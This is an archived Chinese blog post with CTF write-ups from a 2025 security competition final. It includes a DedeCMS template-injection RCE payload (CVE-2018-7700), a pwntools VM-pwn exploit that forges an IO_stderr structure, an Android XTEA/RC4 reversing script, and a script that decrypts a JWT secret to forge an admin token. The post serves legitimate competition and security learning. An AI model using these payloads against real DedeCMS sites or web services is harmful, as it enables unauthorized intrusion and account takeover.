---
title: 2025 Software System Competition Final WriteUp
author: Z3n1th
blog_name: Z3n1th Blog
blog_url: https://z3n1th1.com/
source_url: https://z3n1th1.com/2025/05/2025-software-system-competition-final-writeup
published_at: '2025-05-22'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- Traffic Analysis
- dedecms
- Android Reverse
summary: Z3n1th blog
license: 版权归原作者所有
content_hash: sha256:8f28bab16e3228609f34fdc412e85e73668a255b0d5d7fd541d014043772b2a8
---

> **原文标题**：2025 Software System Competition Final WriteUp
> **作者 / 博客**：Z3n1th（[Z3n1th Blog](https://z3n1th1.com/)）
> **原文链接**：<https://z3n1th1.com/2025/05/2025-software-system-competition-final-writeup>
> **发布日期**：2025-05-22 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 2025软件系统安全赛决赛 WriteUp

## Backup

打开靶机的时候发现需要很久的时间(估计是在拉 docker 然后有点慢),那就刷新的时候发现进入到了 `/install/index.php`,发现可以自己配置数据库,那就直接本地起个 MySQL 然后设置一下允许任何 IP 连接然后就是让远程连接到本地(赛中就改成内网的 IP 就行)

```sql
CREATE USER 'root'@'%' IDENTIFIED BY 'abc123';
GRANT ALL PRIVILEGES ON *.* TO 'root'@'%' WITH GRANT OPTION;
FLUSH PRIVILEGES;

bind-address = 0.0.0.0
```

![image.png](./images/01.webp)

然后可以设置默认账号密码为 `admin:admin` (然后可以看本地的 MySQL 里面的数据验证发现密码也是 admiin),那就能直接访问后台了,后面的 RCE 就有很多方法了,这里直接用打 tags.php 的 RCE 的 payload(CVE-2018-7700)

```php
/dede/tag_test_action.php?url=a&token=&partcode={dede:field%20name=%27source%27%20runphp=%27yes%27}echo%20`tac%20/flag`;{/dede:field}
```

## app debug

这里先打开 JEB 分析发现其实逻辑也就是一个 Check 函数(校验一个 16 位十六进制的 flag)

![image.png](./images/02.webp)

![image.png](./images/03.webp)

然后呢看到了 `public static native boolean check(int arg0, int arg1)`,那我们就打开 so 文件逆一下,函数这里直接搜 Check 然后在 `Java_com_example_crackme_Check_dec` 函数里面看到了一个 key 和一眼顶针的 RC4

![image.png](./images/04.webp)

然后查看 `Java_com_example_crackme_Check_check` 函数发现是一个 XTEA,然后去找 key 和密文

![image.png](./images/05.webp)

这里的 key 在 v10

![image.png](./images/06.webp)

然后密文就是 a3 和 a4(因为进行了32轮 XTEA 加密),那总的顺序就是先 XTEA 解密然后再 RC4 进行加密然后得到明文然后补充 `==` 就是 flag 了,脚本如下

```python
from Crypto.Cipher import ARC4
import base64

def xtea(v0, v1, keys, rounds=32):
    delta = 0x61C88647
    total_sum = (-delta * rounds) & 0xFFFFFFFF
    for _ in range(rounds):
        v1 = (v1 - ((v0 + ((v0 >> 5) ^ (v0 << 4))) ^ (total_sum + keys[(total_sum >> 11) & 3]))) & 0xFFFFFFFF
        total_sum = (total_sum + delta) & 0xFFFFFFFF
        v0 = (v0 - ((v1 + ((v1 >> 5) ^ (v1 << 4))) ^ (total_sum + keys[total_sum & 3]))) & 0xFFFFFFFF
    return v0, v1

def rc4(plaintext_str, rc4_key_str):
    plaintext_bytes = plaintext_str.encode()
    cipher = ARC4.new(rc4_key_str.encode())
    encrypted = cipher.encrypt(plaintext_bytes)
    return base64.b64encode(encrypted).decode()

keys = [0xA56BABCD, 0x12345678, 0xABCDEF12, 0x87654321]
ciphers = [0xE9364656, 0xA65B3B33]
rc4_key = "MySecretKey123"

v0, v1 = xtea(ciphers[0], ciphers[1], keys)
print("[XTEA] =>", [hex(v0), hex(v1)])

plaintext = f"{v0:08x}{v1:08x}"
print("Plaintext:", plaintext)

flag = rc4(plaintext, rc4_key)
print("[+] flag:", f"flag{{{flag}}}")
#tVcQM0fVK784sOiIxsgtAA==
```

## vvmm

常规检查，程序为64位，开启了 `NX` 和 `PIE`

![Pasted image 20250518224307.png](./images/07.webp)

`ida` 打开发现，整个题目只有一个输入点，长度很长，但没有直接溢出，根据分析内容和题目名字，可以判断这是一道 `vm-pwn` 类型题目

![Pasted image 20250518153541.png](./images/08.webp)

对输入的值有判断是否以 `==` 结尾，猜测输入内容需要进行 `base64` 编码，下面的内容是对输入的 `base64密文` 进行解码。

![Pasted image 20250518225221.png](./images/09.webp)

此处 `v1` 被转换为函数执行

![Pasted image 20250518231005.png](./images/10.webp)

```python
from pwn import *
import base64

# p = process("./vvmm")
p = remote("192.0.100.2", 9999)

payload = []

# 初始寄存器设置
payload.extend(
    [
        f"mov edi [{0x108212d}]",
        f"mov esi [{0x108212c}]",
        f"sub esi {0x2044E0}",
    ]
)

# 寄存器复制
for reg in ["eax", "ebx", "ecx", "edx"]:
    payload.append(f"mov {reg} esi")

# 寄存器偏移计算
payload.extend(
    [
        f"add eax {0x2044E0}",
        f"add ebx {0x202228}",
        f"add ecx {0x2044b8}",
        f"add edx {0x58740}",
    ]
)

# 构造伪造的IO_stderr结构体
io_struct_writes = [
    (0, 0x243B8020),
    (1, 48),
    (8, 0),
    (8 + 1, 0),
    (10, 1),
    (10 + 1, 0),
    (14, 1),
    (14 + 1, 0),
    (48, 0),
    (48 + 1, 0),
    (6, 0),
    (6 + 1, 0),
    (12, 0),
    (12 + 1, 0),
    (54, "ebx"),
    (54 + 1, "edi"),
    (56, "ecx"),
    (56 + 1, "edi"),
    (16, "edx"),
    (16 + 1, "edi"),
    (40, "eax"),
    (40 + 1, "edi"),
]

for offset, value in io_struct_writes:
    target = f"[{0x1082134 + offset}]"
    payload.append(f"mov {target} {value}")

# 追加回车符
payload = "\n".join(payload)
# 转换为base64编码
payload = base64.b64encode(payload.encode("utf-8"))

p.sendafter("Input packet: ", payload)
p.interactive()
```

![Pasted image 20250518152754.png](./images/11.webp)

## Seijaku

感谢 Carbofish 师傅提供的 WP 和思路让小弟复现
最遗憾和难绷的一集(11 点就卡在 jwt 伪造但是失败了),给的流量里面有一个文件的客户端,脱壳后逆向能发现 C2 通信初始化和交互处理的逻辑,也符合了 hint2 说的 CRC64 校验后生成通信密钥然后一个 RC4 加密然后就发送数据,这里⼋字节密钥会在连接上服务器的第⼀个数据包发送,然后和固定密钥异或得到 RC4 key 然后解密流量包,然后直接看到账号密码

![image.png](./images/12.webp)

![image.png](./images/13.webp)

![image.png](./images/14.webp)

解密的内容就是从第 9 个直接开始所有的发送数据(坑点是中间断了 27 字节然后后面的会全断掉)

![image.png](./images/15.webp)

然后发现确实能访问到 scalar,然后能发现有一堆 API,这里全部测试了一下发现可以用 `Create Session` 的功能获取 cookie 然后去进行访问,这里在 `Host File Share` 能访问到文件有 `hint.py,db.sqlite3,.env`,这里是 `user:user` 我真是纯猜测的

![81257cd7801747d5ddcafae8ad7ee7f.png](./images/16.webp)

hint.py

```python
import uuid
from datetime import UTC, datetime
from enum import StrEnum, auto

import sqlalchemy as sa
from sqlalchemy.orm import (
    DeclarativeBase,
    Mapped,
    declarative_base,
    mapped_column,
    relationship,
)
from sqlalchemy_utils import Password, PasswordType, StringEncryptedType
from sqlalchemy_utils.types.encrypted.encrypted_type import AesGcmEngine

from ..config import settings_dependency

Base: type[DeclarativeBase] = declarative_base()

class GUID(sa.TypeDecorator):
    """
    Platform-independent GUID type.

    Uses PostgreSQL's UUID type, otherwise uses CHAR(32), storing as stringified hex
    values.

    Credit: https://gist.github.com/gmolveau/7caeeefe637679005a7bb9ae1b5e421e
    """

    impl = sa.CHAR

    cache_ok = True

    def load_dialect_impl(self, dialect):
        if dialect.name == "postgresql":
            return dialect.type_descriptor(sa.UUID())
        else:
            return dialect.type_descriptor(sa.CHAR(32))

    def process_bind_param(self, value, dialect):
        if dialect.name == "postgresql":
            return value

        match value:
            case uuid.UUID(hex=uuid_hex):
                return uuid_hex
            case None:
                return value
        return uuid.UUID(value).hex

    def process_result_value(self, value, dialect):
        if value is None or isinstance(value, uuid.UUID):
            return value
        return uuid.UUID(value)

class Clients(Base):
    __tablename__ = "clients"

    id_: Mapped[uuid.UUID] = mapped_column(
        GUID, primary_key=True, default=lambda: str(uuid.uuid4())
    )
    client_name: Mapped[str] = mapped_column(nullable=False, index=True, unique=True)
    encrypt_key: Mapped[str] = mapped_column(
        StringEncryptedType(
            sa.Unicode,
            key=lambda: bytes.fromhex(settings_dependency().encryption_key),
            engine=AesGcmEngine,
        ),
        nullable=False,
    )
    last_seen: Mapped[datetime | None] = mapped_column(nullable=True)
    last_from: Mapped[str | None] = mapped_column(nullable=True)

    owner_id: Mapped[int] = mapped_column(
        sa.ForeignKey("users.id_"), nullable=False, index=True
    )
    owner: Mapped["Users"] = relationship(back_populates="clients")

    created_at: Mapped[datetime] = mapped_column(
        nullable=False, default=sa.func.now(UTC)
    )
    updated_at: Mapped[datetime] = mapped_column(
        nullable=False, default=sa.func.now(UTC), onupdate=sa.func.now(UTC)
    )

class UserRoles(StrEnum):
    admin = auto()
    """Admin user, can do anything"""
    user = auto()
    """Normal user, can only manage their own clients"""
    client = auto()
    """Client user, can only manage their own client"""

class Users(Base):
    __tablename__ = "users"

    id_: Mapped[int] = mapped_column(primary_key=True, autoincrement=True, index=True)
    role: Mapped[UserRoles] = mapped_column(nullable=False, index=True)
    username: Mapped[str] = mapped_column(nullable=False, index=True, unique=True)
    password: Mapped[Password] = mapped_column(PasswordType(schemes=["argon2"]))
    jwt_secret: Mapped[bytes | None] = mapped_column(
        StringEncryptedType(
            sa.Unicode,
            key=lambda: bytes.fromhex(settings_dependency().encryption_key),
            engine=AesGcmEngine,
        )
    )

    clients: Mapped[list[Clients]] = relationship(cascade="all, delete")

    created_at: Mapped[datetime] = mapped_column(
        nullable=False, default=sa.func.now(UTC)
    )
    updated_at: Mapped[datetime] = mapped_column(
        nullable=False, default=sa.func.now(UTC), onupdate=sa.func.now(UTC)
    )
```

这里主要直接看 Users 的类和 db 文件里的 `jwt_secret` 部分(这里当时测试了 Argon2 的不同位数生成的密码发现长度是一样的),然后发现 `jwt_secret` 部分为 `Upp8UBhPveEs2kuoXgDROebXRRYT+mB0Hb8gNMwtD+2NAv5GhaEMlW6CWpCnyW1496LV+Z2952EwbsHDDGFzd1/e6PRkUtqHlOdGKPTXZINZOLI+PbfUckYikgsRjNJPQUdy3pS2Xf/bT5MAsg0piQIUhpCAdmjHpx+ujbnSNhQ==`,然后因为加密算法是 AES-GCM,然后我们需要写脚本解密 `jwt_secret`,这里需要看一下源码

![image.png](./images/17.webp)

这会导致解出来的是字节流形式的,然后直接把这玩意用’‘包裹起来就是 jwt_secret

```python
from Crypto.Cipher import AES
from Crypto.Util import Counter
import base64
import binascii
import jwt

from cryptography.exceptions import InvalidTag
from cryptography.fernet import Fernet
from cryptography.hazmat.backends import default_backend
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.ciphers import (
        algorithms,
        Cipher,
        modes
    )

BLOCK_SIZE = 16
IV_BYTES_NEEDED = 12
TAG_SIZE_BYTES = BLOCK_SIZE

value = "pp8UBhPveEs2kuoXgDROebXRRYT+mB0Hb8gNMwtD+2NAv5GhaEMlW6CWpCnyW1496LV+Z2952EwbsHDDGFzd1/e6PRkUtqHlOdGKPTXZINZOLI+PbfUckYikgsRjNJPQUdy3pS2Xf/bT5MAsg0piQIUhpCAdmjHpx+ujbnSNhQ=="
decrypted = base64.b64decode(value)
iv = decrypted[:IV_BYTES_NEEDED]
tag = decrypted[IV_BYTES_NEEDED:IV_BYTES_NEEDED + TAG_SIZE_BYTES]
decrypted = decrypted[IV_BYTES_NEEDED + TAG_SIZE_BYTES:]
digest = hashes.Hash(hashes.SHA256(), backend=default_backend())
digest.update(binascii.unhexlify("a86ba5631f1a575d63d8a8d789ed3e68967998fde3d5e2ba035b4e34986715c8"))
key = digest.finalize()
print(key)
# print(binascii.hexlify(key))
cipher = Cipher(
    algorithms.AES(key),
    modes.GCM(iv, tag),
    backend=default_backend()
)
decryptor = cipher.decryptor()
try:
    # decrypted = decryptor.update(decrypted) + decryptor.finalize()
    # print("decrypted", binascii.hexlify(decrypted))
    token = jwt.encode({"uid":1,"sub":"admin","role":"admin","exp":1757631022},algorithm="HS256",key=decrypted)
    # example ="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1aWQiOjIsInN1YiI6InVzZXIiLCJyb2xlIjoidXNlciIsImV4cCI6MTc0NzYzMTAyMn0.4WC0yMCGCQAVy6gGkMvmWbo4YRoz02II7oPCB7dnYcs"
    # ds = jwt.decode(example, algorithms="HS256", key=key)
    print(token)
except Exception as e:
    print("Error", e)
```

别的 web 题在 AsaL1n 师傅[博客](https://asal1n.github.io/2025/05/20/2025%20%E8%BD%AF%E4%BB%B6%E8%B5%9B%E6%80%BB%E5%86%B3%E8%B5%9B%E8%AE%B0%E5%BD%95/)有,还是太强了(最近好多 ddl 没空复现,复现了可能会更新此文吧,当然是得有空)

这次比赛怎么说呢,感觉还是长沙的魔力让自己确实想开了许多东西吧(虽然没有去找一个朋友吃饭),然后比赛结果也就一般般感觉挺遗憾的,怎么说呢希望以后能更好自己更强一点,生活中虽然会沮丧但是肯定要继续努力!
